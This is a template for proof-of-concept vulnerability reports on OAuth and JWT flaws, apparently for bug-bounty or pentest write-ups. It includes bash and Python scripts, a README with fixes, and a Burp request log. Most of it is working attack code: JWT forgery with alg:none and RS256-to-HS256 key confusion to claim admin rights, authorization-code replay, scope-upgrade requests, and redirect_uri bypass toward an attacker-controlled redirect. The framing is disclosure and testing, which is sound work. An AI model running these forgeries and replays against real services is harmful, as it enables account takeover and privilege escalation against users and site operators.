---
type: oauth_jwt
---

# OAuth / JWT PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: {ATTACK_CATEGORY} on {ENDPOINT}
# Categories: A=alg_none, B=alg_swap, C=claim_tamper, D=state_csrf,
#             E=redirect_bypass, F=scope_upgrade, G=code_replay
set -euo pipefail

TARGET="https://{TARGET_HOST}"
PROTECTED_ENDPOINT="{PROTECTED_ENDPOINT}"   # e.g. /api/admin/users
USER_TOKEN_RAW="{USER_TOKEN}"               # baseline (low-privilege) JWT
ATTACK_CATEGORY="{ATTACK_CATEGORY}"          # one of A/B/C/D/E/F/G

# --- Helper: base64url encode/decode (no padding) ---
b64url_enc() { python3 -c 'import sys,base64;print(base64.urlsafe_b64encode(sys.stdin.read().encode()).decode().rstrip("="))'; }
b64url_dec() { python3 -c 'import sys,base64,os;d=sys.stdin.read();d+="=" * (-len(d)%4);print(base64.urlsafe_b64decode(d).decode())'; }

decode_jwt() {
  local token="$1"; local part="$2"
  echo -n "$token" | cut -d. -f"$part" | b64url_dec
}

baseline_check() {
  echo "=== Baseline: original (low-priv) token against protected endpoint ==="
  curl -sS -o /tmp/baseline_body.json -w "HTTP %{http_code}\n" \
    -H "Authorization: Bearer ${USER_TOKEN_RAW}" \
    "${TARGET}${PROTECTED_ENDPOINT}"
  echo ""
}

attack_alg_none() {
  echo "=== Category A: alg:none ==="
  local hdr='{"alg":"none","typ":"JWT"}'
  local payload="$(decode_jwt "$USER_TOKEN_RAW" 2 | jq -c '.role="admin"|.is_admin=true')"
  local hdr_b64="$(echo -n "$hdr" | b64url_enc)"
  local pl_b64="$(echo -n "$payload" | b64url_enc)"
  local forged="${hdr_b64}.${pl_b64}."
  echo "Forged token: $forged"
  curl -sS -o /tmp/attack_body.json -w "HTTP %{http_code}\n" \
    -H "Authorization: Bearer ${forged}" \
    "${TARGET}${PROTECTED_ENDPOINT}"
}

attack_claim_tamper() {
  # Requires Tier 1/2 sig bypass (alg:none) to have succeeded
  attack_alg_none
}

attack_redirect_bypass() {
  echo "=== Category E: redirect_uri bypass ==="
  curl -sS -i -o /tmp/attack_body.txt -w "HTTP %{http_code}\n" \
    "{IDP_AUTHZ_URL}?response_type=code&client_id={CLIENT_ID}&redirect_uri={ATTACKER_REDIRECT}&state=test"
}

attack_code_replay() {
  echo "=== Category G: authorization_code replay ==="
  echo "Use code C twice against /token endpoint (manual; UI-flow tied)"
  for i in 1 2; do
    echo "--- attempt $i ---"
    curl -sS -X POST "${TARGET}{TOKEN_ENDPOINT}" \
      -d "grant_type=authorization_code&code={CAPTURED_CODE}&client_id={CLIENT_ID}&redirect_uri={REDIRECT_URI}"
  done
}

baseline_check
case "$ATTACK_CATEGORY" in
  A) attack_alg_none ;;
  B) echo "Category B (alg swap) — see poc.py for full RSA→HS256 swap" ;;
  C) attack_claim_tamper ;;
  D) echo "Category D (state CSRF) — see README.md for browser-driven repro" ;;
  E) attack_redirect_bypass ;;
  F) echo "Category F (scope upgrade) — see poc.py" ;;
  G) attack_code_replay ;;
  *) echo "Unknown category"; exit 1 ;;
esac

# Verdict heuristic
ATTACK_STATUS=$(grep -oE 'HTTP [0-9]+' /tmp/attack_body.json 2>/dev/null | tail -1 | awk '{print $2}' || echo "")
if [[ "$ATTACK_STATUS" =~ ^(200|201|204)$ ]]; then
  echo "[VULNERABLE] Forged/abused token accepted (HTTP $ATTACK_STATUS)"
  exit 0
elif [[ "$ATTACK_STATUS" =~ ^(401|403)$ ]]; then
  echo "[NOT_VULNERABLE] Properly rejected (HTTP $ATTACK_STATUS)"
  exit 1
else
  echo "[NEEDS_REVIEW] Unexpected status: $ATTACK_STATUS"
  exit 2
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

OAuth / JWT vulnerability (category {ATTACK_CATEGORY}) on {ENDPOINT}.

Categories:
  A = alg:none signature bypass
  B = RS256 → HS256 key confusion (public key as HMAC secret)
  C = Claim tampering after sig bypass
  D = OAuth state CSRF (browser-driven; this script verifies state validation)
  E = redirect_uri bypass
  F = Scope upgrade in token request
  G = authorization_code replay
"""
import base64
import hashlib
import hmac
import json
import sys
from urllib.parse import urlencode

import requests

TARGET = "https://{TARGET_HOST}"
PROTECTED_ENDPOINT = "{PROTECTED_ENDPOINT}"
TOKEN_ENDPOINT = "{TOKEN_ENDPOINT}"           # e.g. https://idp.example.com/oauth/token
AUTHZ_URL = "{IDP_AUTHZ_URL}"                  # e.g. https://idp.example.com/authorize
USER_TOKEN = "{USER_TOKEN}"                    # baseline JWT
RSA_PUBLIC_KEY_PEM = """{RSA_PUBLIC_KEY_PEM}"""   # PEM string, including BEGIN/END
CLIENT_ID = "{CLIENT_ID}"
CLIENT_SECRET = "{CLIENT_SECRET}"
REDIRECT_URI = "{REDIRECT_URI}"
ATTACKER_REDIRECT = "{ATTACKER_REDIRECT}"
CAPTURED_CODE = "{CAPTURED_CODE}"
CATEGORY = "{ATTACK_CATEGORY}"


def b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())


def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def decode_jwt(token: str) -> tuple[dict, dict, str]:
    h, p, sig = token.split(".")
    return json.loads(b64url_decode(h)), json.loads(b64url_decode(p)), sig


def encode_jwt(header: dict, payload: dict, signature: bytes = b"") -> str:
    h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    s = b64url_encode(signature)
    return f"{h}.{p}.{s}"


def attack_alg_none() -> str:
    h, p, _ = decode_jwt(USER_TOKEN)
    h["alg"] = "none"
    p.update({"role": "admin", "is_admin": True, "scope": "admin:write"})
    return encode_jwt(h, p, b"")


def attack_alg_swap_rs_to_hs() -> str:
    h, p, _ = decode_jwt(USER_TOKEN)
    h["alg"] = "HS256"
    p.update({"role": "admin", "is_admin": True})
    signing_input = (
        b64url_encode(json.dumps(h, separators=(",", ":")).encode())
        + "."
        + b64url_encode(json.dumps(p, separators=(",", ":")).encode())
    ).encode()
    sig = hmac.new(RSA_PUBLIC_KEY_PEM.encode(), signing_input, hashlib.sha256).digest()
    return signing_input.decode() + "." + b64url_encode(sig)


def attack_redirect_bypass() -> requests.Response:
    params = {
        "response_type": "code",
        "client_id": CLIENT_ID,
        "redirect_uri": ATTACKER_REDIRECT,
        "state": "test",
    }
    return requests.get(AUTHZ_URL + "?" + urlencode(params), allow_redirects=False, timeout=10)


def attack_scope_upgrade() -> requests.Response:
    return requests.post(
        TOKEN_ENDPOINT,
        data={
            "grant_type": "authorization_code",
            "code": CAPTURED_CODE,
            "client_id": CLIENT_ID,
            "client_secret": CLIENT_SECRET,
            "redirect_uri": REDIRECT_URI,
            "scope": "admin:write users:delete",
        },
        timeout=10,
    )


def attack_code_replay() -> tuple[requests.Response, requests.Response]:
    payload = {
        "grant_type": "authorization_code",
        "code": CAPTURED_CODE,
        "client_id": CLIENT_ID,
        "client_secret": CLIENT_SECRET,
        "redirect_uri": REDIRECT_URI,
    }
    r1 = requests.post(TOKEN_ENDPOINT, data=payload, timeout=10)
    r2 = requests.post(TOKEN_ENDPOINT, data=payload, timeout=10)
    return r1, r2


def hit_protected(token: str) -> requests.Response:
    return requests.get(
        TARGET + PROTECTED_ENDPOINT,
        headers={"Authorization": f"Bearer {token}"},
        timeout=10,
    )


def main() -> int:
    base = hit_protected(USER_TOKEN)
    print(f"[baseline] status={base.status_code}")

    if CATEGORY == "A":
        forged = attack_alg_none()
    elif CATEGORY == "B":
        forged = attack_alg_swap_rs_to_hs()
    elif CATEGORY == "C":
        # Claim tamper depends on prior sig bypass (A or B)
        forged = attack_alg_none()
    elif CATEGORY == "E":
        r = attack_redirect_bypass()
        loc = r.headers.get("Location", "")
        print(f"[redirect_bypass] status={r.status_code} location={loc}")
        if r.status_code in (302, 303) and ATTACKER_REDIRECT.split("/")[2] in loc and "code=" in loc:
            print("\n[VULNERABLE] redirect_uri attacker-controlled with code")
            return 0
        print("\n[NOT_VULNERABLE] redirect_uri validation enforced")
        return 1
    elif CATEGORY == "F":
        r = attack_scope_upgrade()
        body = r.json() if r.headers.get("Content-Type", "").startswith("application/json") else {}
        print(f"[scope_upgrade] status={r.status_code} scope_returned={body.get('scope')}")
        if "admin:write" in body.get("scope", "") or "users:delete" in body.get("scope", ""):
            print("\n[VULNERABLE] elevated scope returned")
            return 0
        return 1
    elif CATEGORY == "G":
        r1, r2 = attack_code_replay()
        b1 = r1.json() if r1.ok else {}
        b2 = r2.json() if r2.ok else {}
        print(f"[code_replay] r1.status={r1.status_code} r2.status={r2.status_code}")
        if r1.status_code == 200 and r2.status_code == 200 and b1.get("access_token") and b2.get("access_token"):
            print("\n[VULNERABLE] authorization_code accepted twice")
            return 0
        return 1
    else:
        print(f"[ERROR] unsupported category: {CATEGORY}")
        return 2

    print(f"[forged_jwt] {forged}")
    r = hit_protected(forged)
    print(f"[attack] status={r.status_code} body={r.text[:300]}")

    if base.status_code in (401, 403) and r.status_code in (200, 201, 204):
        print("\n[VULNERABLE] forged/tampered JWT accepted")
        return 0

    print("\n[NOT_VULNERABLE] verifier rejected")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: OAuth / JWT — {ATTACK_CATEGORY_NAME}
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

{ATTACK_SUMMARY_ONE_LINER}

The application's token verification / OAuth flow accepts {ATTACK_CATEGORY_NAME}, allowing
an attacker to {IMPACT_SHORT}.

## Reproduction

### Prerequisites
1. A baseline (low-privilege) JWT token (`{USER_TOKEN}`)
2. (For Category B) the RSA public key from `{JWKS_URL}` or `/pem` endpoint
3. (For Category D-G) browser session for OAuth flow capture
4. `python3 + requests` (for poc.py) or `curl + jq + python3` (for poc.sh)

### Steps
1. Fill placeholders in `poc.py` (or `poc.sh` for simpler categories).
2. Set `CATEGORY = "{ATTACK_CATEGORY}"` (A/B/C/D/E/F/G).
3. Run: `python3 poc.py`.

### Expected output
```
[VULNERABLE] forged/tampered JWT accepted
```

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Authentication bypass**: arbitrary impersonation as any user (including admin/root role)
- **Privilege escalation**: low-priv user → admin via {ATTACK_CATEGORY}
- **Account takeover**: full ATO of any user with a known sub claim
- **Compliance**: NIST 800-63B / OWASP A07:2021 violation; mandatory disclosure under most contracts
- **Cascade**: leaked tokens are typically valid for hours/days → blast radius covers entire session lifetime

## Suggested Fix

### For JWT verification (Categories A/B/C)
- **Pin algorithm to key**: server must enforce `alg=RS256` (or whatever was configured) at config level, not trust token's `alg` header
- **Reject `alg:none` unconditionally**
- **Validate signature against the correct key type** (RSA public key must be used with RSA verify, not HMAC)
- **Enforce `kid` allowlist**: only resolve `kid` against an allowlist; never path-traverse, SQL-inject, or fetch from `jku`/`x5u` URLs
- **Validate `iss`, `aud`, `exp`, `nbf`** explicitly

### For OAuth flow (Categories D/E/F/G)
- **`state` parameter**: must be cryptographically random per request, validated on callback. Reject empty/missing/reused state
- **`redirect_uri` strict match**: server must compare against allowlist of exact URIs (no prefix/suffix/subdomain matching)
- **PKCE**: enforce S256 method; reject `plain` or absent code_challenge
- **Scope downscoping only**: token request must subset original authorization scope
- **Single-use codes**: invalidate `authorization_code` after first redemption; expire within 60s
- **Refresh token rotation**: rotate refresh_token on every use; invalidate old refresh_token immediately

### Defense in depth
- Sign tokens with EdDSA (Ed25519) where possible (no alg confusion attack surface)
- Add server-side session table for revocation (don't rely solely on JWT exp)
- Log all sig validation failures for SIEM monitoring
```

## burp.xml

```xml
<?xml version="1.0"?>
<!DOCTYPE items [<!ELEMENT items (item)*> <!ELEMENT item (time, url, host, port, protocol, method, path, extension, request, status, responselength, mimetype, response, comment)>]>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{PROTECTED_ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{PROTECTED_ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {PROTECTED_ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Authorization: Bearer {FORGED_JWT}
Accept: application/json

]]></request>
    <comment>OAuth/JWT — Category {ATTACK_CATEGORY} forged token. Expected: 200 with admin/victim data.</comment>
  </item>
</items>
```
